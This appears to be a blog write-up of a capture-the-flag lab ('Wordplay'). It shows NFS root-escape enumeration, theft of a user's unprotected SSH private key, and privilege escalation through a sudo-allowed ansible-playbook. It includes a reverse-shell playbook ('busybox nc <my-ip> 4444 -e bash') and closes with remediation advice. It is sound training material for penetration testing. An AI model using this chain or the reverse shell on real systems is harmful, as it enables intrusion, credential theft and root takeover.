+++
date = '2026-12-16T21:49:41+03:00'
draft = false
title = 'Wordplay — HackSmarter'
tags = ["HackSmarter", "Linux", "Medium", "OSCP-LK", "NFS", "SSH", "WordPress", "Ansible", "Privilege Escalation", "CTF Writeup"]
feature = 'feature.png'
showTableOfContents = true
+++

## Overview

Wordplay is a medium HackSmarter lab from the OSCP-LK set, a collection of machines designed in the style of the PEN-200 labs and exam. The target exposed SSH, a WordPress site, and NFS. I enumerated the NFS export with **NetExec** and found that root escape was enabled, which let me browse the full filesystem and recover a private SSH key for `martin`. After logging in over SSH, I abused a `NOPASSWD` sudo rule for `ansible-playbook` to execute a malicious playbook and catch a root shell.

## Step 1: Reconnaissance and Enumeration

I started with a full port scan against the target (10.1.64.138).

```
nmap -sV -sC -p- 10.1.64.138
```

```
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 62 OpenSSH 10.2p1 Ubuntu 2ubuntu3.2 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    syn-ack ttl 62 Apache httpd 2.4.66 ((Ubuntu))
|_http-server-header: Apache/2.4.66 (Ubuntu)
|_http-generator: WordPress 6.9.4
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: The Wired
111/tcp  open  rpcbind syn-ack ttl 62 2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      33279/tcp   mountd
|   100005  1,2,3      45707/udp   mountd
|   100005  1,2,3      55916/udp6  mountd
|   100005  1,2,3      57465/tcp6  mountd
|   100021  1,3,4      40220/udp6  nlockmgr
|   100021  1,3,4      44867/tcp6  nlockmgr
|   100021  1,3,4      46083/tcp   nlockmgr
|   100021  1,3,4      46676/udp   nlockmgr
|   100024  1          44761/tcp   status
|   100024  1          46717/tcp6  status
|   100024  1          46768/udp   status
|   100024  1          55714/udp6  status
|   100227  3           2049/tcp   nfs_acl
|_  100227  3           2049/tcp6  nfs_acl
2049/tcp open  nfs_acl syn-ack ttl 62 3 (RPC #100227)
```

**Key Findings:**

- SSH (22) was open and allowed password authentication.
- HTTP (80) served a WordPress 6.9.4 site titled "The Wired" using the Twenty Twenty-Five theme.
- NFS (2049) was exposed through rpcbind, which made it worth enumerating for accessible exports.

### SSH

I checked the SSH service and confirmed that password authentication was enabled.

![](ssh-password-auth.png)

### HTTP

The web server hosted a WordPress instance.

![](wordpress-home.png)

### NFS

I enumerated the NFS service with **NetExec**. The output showed a `documents` share and indicated that root escape was enabled, meaning I was not restricted to the exported directory and could browse other paths on the server.

```
nxc nfs 10.1.64.138 -u '' -p '' --shares
```

![](nfs-shares.png)

I also mounted the exported share locally to inspect it directly.

```
mkdir -p /tmp/Wordplay
sudo mount 10.1.64.138:/var/nfs/documents /tmp/Wordplay
```

![](nfs-mount.png)

With root escape available, I enumerated the filesystem from the NFS service itself, starting at the root.

```
nxc nfs 10.1.64.138 --ls '/'
```

![](nfs-ls-root.png)

The `/home` directory contained a single user, `martin`.

```
nxc nfs 10.1.64.138 --ls '/home'
```

![](nfs-ls-home.png)

Inside `martin`'s home directory I found `user.txt` and a `.ssh` folder.

```
nxc nfs 10.1.64.138 --ls '/home/martin'
```

![](nfs-ls-martin.png)

## Step 2: Initial Access

I listed the contents of the `.ssh` directory and found a private key.

```
nxc nfs 10.1.64.138 --ls '/home/martin/.ssh'
```

![](nfs-ls-ssh.png)

I downloaded the key to my machine.

```
nxc nfs 10.1.64.138 --get-file '/home/martin/.ssh/id_rsa' id_rsa
```

![](get-ssh-key.png)

I checked the key with `ssh2john` and confirmed it was not password protected.

```
ssh2john id_rsa
```

```
id_rsa has no password!
```

After fixing the file permissions, I used the key to log in as `martin`.

```
chmod 600 id_rsa
ssh -i id_rsa martin@10.1.64.138
```

![](ssh-martin.png)

## Step 3: Privilege Escalation

I enumerated the account's group memberships and sudo permissions.

```
id
```

![](id-martin.png)

```
sudo -l
```

![](sudo-l.png)

`martin` could run `/usr/bin/ansible-playbook` as root with `NOPASSWD`. That was a direct privilege escalation path.

![](gtfobins-ansible.png)

I created a malicious playbook. My first attempt used an interactive shell payload, but it failed in this session.

![](ansible-playbook-attempt.png)

I switched to a reverse shell payload using `busybox nc` and pointed it back to my listener.

```
echo '[{hosts: localhost, tasks: [shell: busybox nc <my-ip> 4444 -e bash]}]' > /tmp/privesc
```

I started a listener with **Penelope**.

```
penelope -M
```

```
listeners add -i tun0 -p 4444
```

Then I ran the playbook with sudo.

```
sudo /usr/bin/ansible-playbook /tmp/privesc
```

![](ansible-playbook-rce.png)

The callback landed as root.

![](penelope-root.png)

![](root-flag.png)

## Conclusion

This lab was a clean chain from exposed NFS to full root compromise:

1. NFS enumeration revealed an exported share and root escape.
2. I browsed the filesystem over NFS and recovered `martin`'s unprotected SSH private key.
3. I logged in as `martin` over SSH.
4. A `NOPASSWD` sudo rule for `ansible-playbook` allowed me to execute a malicious playbook and gain a root shell.

To secure the environment, the following remediations are recommended:

- **Restrict NFS exports** to trusted hosts, disable root escape/squash misconfigurations, and avoid exposing sensitive filesystem paths.
- **Protect SSH keys** with strong passphrases and ensure private keys are not readable through network services.
- **Audit sudo rules** and avoid granting passwordless access to interpreters or automation tools like `ansible-playbook` that can execute arbitrary commands.
- **Monitor for suspicious Ansible execution** and reverse shell patterns originating from privileged processes.
- **Apply least privilege** to user accounts and limit access to automation tooling on production hosts.
